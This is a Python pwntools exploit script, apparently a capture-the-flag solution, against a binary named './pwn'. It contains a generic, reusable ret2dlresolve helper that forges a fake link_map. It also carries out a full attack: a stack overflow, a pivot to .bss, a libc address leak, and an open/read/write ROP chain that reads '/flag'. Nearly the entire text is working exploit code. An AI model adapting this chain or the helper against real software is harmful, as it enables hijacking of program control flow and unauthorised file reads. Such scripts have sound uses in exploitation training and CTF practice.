#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'debug'

def ret2dlresolve_linkmap(elf, libc_elf, fake_linkmap_addr, got_func, target_func, write_back=True, write_addr=0) -> tuple[bytes, bytes]:
    r"""
    Ret2dlresolve with constructing fake linkmap.

    Arguments:
        elf(ELF): The ELF object of the binary
        libc_elf(ELF): The ELF object of the libc
        fake_linkmap_addr(int): Address where the fake link map will be placed
        got_func(str): Name of the function to be used/replaced
        target_func(str/list): Name of the target function or the list of target gadgets to be resolved
        write_back(bool): Whether to write back to the GOT entry
        write_addr(int): Other address to write the resolved address if write_back is False, 0 for ignored

    Returns:
        tuple[bytes,bytes]:

        dlresolve_rop(bytes): The ROP chain to invoke the dynamic linker resolver(0x18)

        fake_linkmap(bytes): The constructed fake linkmap as bytes(0x100)

    Example:
        >>> plt0 = elf.get_section_by_name(".plt").header.sh_addr
        >>> dlresolve_rop, fake_linkmap = ret2dlresolve_linkmap(elf, libc_elf, linkmap_addr, 'read', 'puts')
        >>> payload = dlresolve_rop + other_gadgets + fake_linkmap
        >>> ...
        >>> dlresolve_rop, fake_linkmap = ret2dlresolve_linkmap(elf, libc_elf, linkmap_addr, 'read', ["pop rdi", "ret"], write_back=False)
    """
    # get the address in got_addr, add the offset, jump to the result address, and write it back to got_addr if write_back is True
    # Actually, the got_addr can be any addr contains the libc address
    # Change the got_addr to get any address you want
    # Change the write_back_addr to to write the resolved address to anywhere you want
    got_addr = elf.got[got_func]
    got_func_offset = libc_elf.symbols[got_func]
    target_func_offset = target_func if isinstance(target_func, int) else (libc_elf.symbols[target_func] if isinstance(target_func, str) else ROP(libc_elf).find_gadget(target_func).address)

    DT_STRTAB = 5
    DT_SYMTAB = 6
    DT_JMPREL = 23

    # construct fake linkmap
    l_addr = target_func_offset - got_func_offset
    l_addr &= 0xFFFFFFFFFFFFFFFF
    fake_linkmap = p64(l_addr) # l_addr, both the resolved address and the write back address will add this offset
    fake_linkmap += p64(0)  # l_name

    # construct fake .dynamic entries 
    fake_linkmap += p64(DT_STRTAB) + p64(0) # (l_ld、l_next) -> fake .dynamic DT_STRTAB, .dynstr can be NULL
    fake_linkmap += p64(DT_SYMTAB) + p64(got_addr - 0x8) # (l_prev、l_add) -> fake .dynamic DT_SYMTAB
    fake_linkmap += p64(DT_JMPREL) + p64(fake_linkmap_addr + 0x40)  # (l_refcnt、l_scope) -> fake .dynamic DT_JMPREL
    
    # construct fake .rela.plt
    write_back_addr = got_addr if write_back else write_addr if write_addr != 0 else (fake_linkmap_addr + 0x8)
    write_back_addr -= l_addr
    write_back_addr &= 0xFFFFFFFFFFFFFFFF
    fake_rela_plt = p64(write_back_addr) + p32(0x7) + p32(0) + p64(0)
    fake_linkmap += fake_rela_plt  # l_info[0, 3] -> fake .rela.plt entry

    # l_info padding
    fake_linkmap += p64(0) * (DT_STRTAB - 3)  # l_info[3, DT_STRTAB]
    fake_linkmap += p64(fake_linkmap_addr + 0x10) # l_info[DT_STRTAB]
    fake_linkmap += p64(0) * (DT_SYMTAB - DT_STRTAB - 1)  # l_info[DT_STRTAB+1, DT_SYMTAB]
    fake_linkmap += p64(fake_linkmap_addr + 0x20) # l_info[DT_SYMTAB]
    fake_linkmap += p64(0) * (DT_JMPREL - DT_SYMTAB - 1)  # l_info[DT_SYMTAB+1, DT_JMPREL]
    fake_linkmap += p64(fake_linkmap_addr + 0x30) # l_info[DT_JMPREL]

    # the rop chain
    plt0 = elf.get_section_by_name(".plt").header.sh_addr
    dlresolve_rop = p64(plt0 + 6) + p64(fake_linkmap_addr) + p64(0)
    
    return dlresolve_rop, fake_linkmap

# p = process('./pwn')
p = gdb.debug('./pwn')
# p = remote("pwn-17073eccfa.challenge.xctf.org.cn", 9999, ssl=True)

elf = ELF('./pwn')
libc_elf = ELF('./libc.so.6')

p.sendafter(b'hey hey what are you doing here?\n', b"AAA".ljust(0x50, b'\x00'))

main_puts = 0x4012B3
main_read = 0x4012B8
read_got = elf.got['read']
new_stack1 = elf.bss() + 0x400

payload = b'A' * 0x70 + p64(new_stack1) + p64(main_read)
p.sendafter(b'I say STOP doing this!\n', payload.ljust(0x200, b'\x00'))

# ret2dlresolve to get pop_rdi gadget
linkmap_addr = new_stack1 + 0x30
dlresolve_rop, fake_linkmap = ret2dlresolve_linkmap(elf, libc_elf, linkmap_addr, 'read', ["pop rdi", "ret"], write_back=False)
payload = b"A" * 0x70 + p64(new_stack1) + dlresolve_rop + p64(read_got) + p64(main_puts) + fake_linkmap
p.send(payload.ljust(0x200, b'\x00'))

# leak libc base address
libc_read = u64(p.recv(6).ljust(8, b'\x00'))
print(f"libc_read: {hex(libc_read)}")
libc_base = libc_read - libc_elf.symbols['read']
print(f"libc_base: {hex(libc_base)}")
libc_rop = ROP(libc_elf)
pop_rdx_rbp = 0x4012FC
pop_rdi = libc_base + libc_rop.find_gadget(['pop rdi', 'ret']).address
pop_rsi = libc_base + libc_rop.find_gadget(['pop rsi', 'ret']).address
libc_open = libc_base + libc_elf.symbols['open']
libc_read = libc_base + libc_elf.symbols['read']
libc_write = libc_base + libc_elf.symbols['write']

# overwrite the return address of read directly
payload = b"A" * 0x98
flag = new_stack1 + 0xe8
payload += p64(pop_rdi) + p64(flag) + p64(pop_rsi) + p64(0) + p64(pop_rdx_rbp) + p64(0) + p64(0) + p64(libc_open)
payload += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(flag) + p64(pop_rdx_rbp) + p64(0x100) + p64(0) + p64(libc_read)
payload += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(flag) + p64(pop_rdx_rbp) + p64(0x100) + p64(0) + p64(libc_write)
payload += b"/flag\x00"
p.send(payload)

p.interactive()